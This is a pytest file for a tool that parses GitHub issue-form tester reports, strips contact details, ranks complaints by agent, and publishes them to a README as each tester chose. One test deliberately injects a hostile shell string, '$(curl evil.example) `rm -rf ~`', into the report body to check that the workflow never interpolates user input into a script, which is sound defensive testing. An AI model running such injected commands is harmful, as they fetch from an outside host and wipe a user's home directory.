"""Tester reports: parsed from the form, contact details removed, filed by area and agent, ranked, published
as each tester chose."""

import json
import re
from pathlib import Path

from tieout import feedback as fb

ROOT = Path(__file__).parent.parent
FORM = ROOT / ".github" / "ISSUE_TEMPLATE" / "user-test-report.yml"
WORKFLOW = ROOT / ".github" / "workflows" / "tester-report.yml"


def form_fields() -> list[tuple[str, list[str]]]:
    """The form's questions in order, with the task boxes, read straight from the template."""
    out: list[tuple[str, list[str]]] = []
    for line in FORM.read_text().splitlines():
        if m := re.match(r"\s{6}label: (.+)$", line):
            out.append((m.group(1).strip().strip('"').replace('\\"', '"'), []))
        elif m := re.match(r'\s{8}- label: "(.+)"$', line):
            out[-1][1].append(m.group(1))
    return out


def body(**answers) -> str:
    """A report as GitHub renders the form: '### <label>' then the answer, '_No response_' when empty."""
    out = []
    for label, boxes in form_fields():
        key = fb.FIELDS[label]
        value = answers.get(key, "_No response_")
        if key == "tasks":
            ticked = answers.get("tasks", [])
            value = "\n".join(f"- [{'X' if b[0] in ticked else ' '}] {b}" for b in boxes)
        out.append(f"### {label}\n\n{value}\n")
    return "\n".join(out)


ANALYST = dict(role="acquisitions analyst", years="4", tasks=["1", "4"], useful="4", trust="2",
               answers="1. Cell D14, source row 12, yes\n4. Would not send, the tone is too salesy",
               worked="The trace view", credit="Role only",
               broke=("- NOI on slide 3 looks wrong vs the rent roll total\n"
                      "- call me 917-555-0142 or jo@corp.com"))
BROKER = dict(role="broker", useful="5", trust="4", answers="all fine", worked="Fast",
              credit="Name and role", name="Dana R.", broke="The NOI number is off by a little on the slide")
PRIVATE = dict(role="underwriter", useful="2", trust="1", answers="-", worked="-", credit="Do not publish",
               broke="Rent roll total wrong")


def test_every_form_field_is_understood():
    assert {label for label, _ in form_fields()} == set(fb.FIELDS)
    assert len(form_fields()[2][1]) == 5


def test_a_report_parses_with_scores_ticked_tasks_and_credit():
    r = fb.parse_issue(body(**ANALYST))
    assert (r["role"], r["useful"], r["trust"], r["tasks"], r["credit"]) == \
        ("acquisitions analyst", 4, 2, ["1", "4"], "Role only")
    assert fb.parse_issue(body(role="x", credit="something else"))["credit"] == "Do not publish"


def test_contact_details_are_the_only_thing_removed():
    t = ("call 917-555-0142, +44 20 7946 0958, jo@corp.com, https://www.linkedin.com/in/jo; "
         "NOI 1,234,567 in 2024")
    out = fb.scrub(t)
    assert not re.search(r"917|7946|jo@|linkedin", out) and "NOI 1,234,567 in 2024" in out


def test_complaints_are_filed_under_the_task_and_the_agent_that_owns_it():
    items = fb.triage(fb.parse_issue(body(**ANALYST)))
    got = {(i["area"], i["theme"], i["agent"]) for i in items}
    assert got == {("trace", "numbers", "underwriter"), ("buyers", "wording", "narrative")}
    assert all(i["low_trust"] for i in items)                  # this tester rated trust 2
    assert not any("917" in i["line"] or "@" in i["line"] for i in items)


def test_the_fix_list_puts_first_what_most_testers_raised_and_sessions_confirm():
    reports = [fb.parse_issue(body(**r)) for r in (ANALYST, BROKER, PRIVATE)]
    ranked = fb.rank(reports, friction_findings=[{"agent": "underwriter", "signal": "number_override"}])
    top = ranked[0]
    assert (top["theme"], top["agent"], top["seen_in_sessions"]) == ("numbers", "underwriter", True)
    assert ranked[0]["testers"] >= ranked[-1]["testers"]
    assert "| 1 |" in fb.fix_list_markdown(ranked)


def test_readme_shows_reports_exactly_as_each_tester_chose():
    reports = [fb.parse_issue(body(**r)) for r in (ANALYST, BROKER, PRIVATE)]
    block = fb.publish(reports)
    assert "**acquisitions analyst**" in block and "**Dana R., broker**" in block
    assert "underwriter" not in block and "Rent roll total wrong" not in block      # do not publish
    assert "917" not in block and "jo@corp.com" not in block
    assert "The NOI number is off by a little on the slide" in block                # words kept as written
    readme = fb.update_readme("x\nReports appear here exactly as written. None yet.\ny", block)
    assert fb.update_readme(readme, fb.publish([])).count(fb.START) == 1


def test_the_thank_you_never_repeats_the_testers_words():
    items = fb.triage(fb.parse_issue(body(**ANALYST)))
    note = fb.thank_you(items)
    assert "salesy" not in note and "NOI" not in note and "2 point(s)" in note


def test_the_action_reads_the_report_only_from_the_environment(tmp_path, monkeypatch):
    out = tmp_path / "t.json"
    monkeypatch.setenv("BODY", body(**ANALYST) + "\n$(curl evil.example) `rm -rf ~`")
    monkeypatch.setenv("OUT", str(out))
    assert fb.main(["x", "action"]) == 0
    res = json.loads(out.read_text())
    assert "user-test" in res["labels"] and all(re.fullmatch(r"[a-z-]+(:[a-z_]+)?", x) for x in res["labels"])
    wf = WORKFLOW.read_text()
    assert "${{ github.event.issue.body }}" in wf.split("env:")[1].split("run:")[0]   # only as env
    assert "github.event.issue.body }}" not in "".join(wf.split("run:")[1:])        # never in a script
    assert "issues: write" in wf and "contents: read" in wf
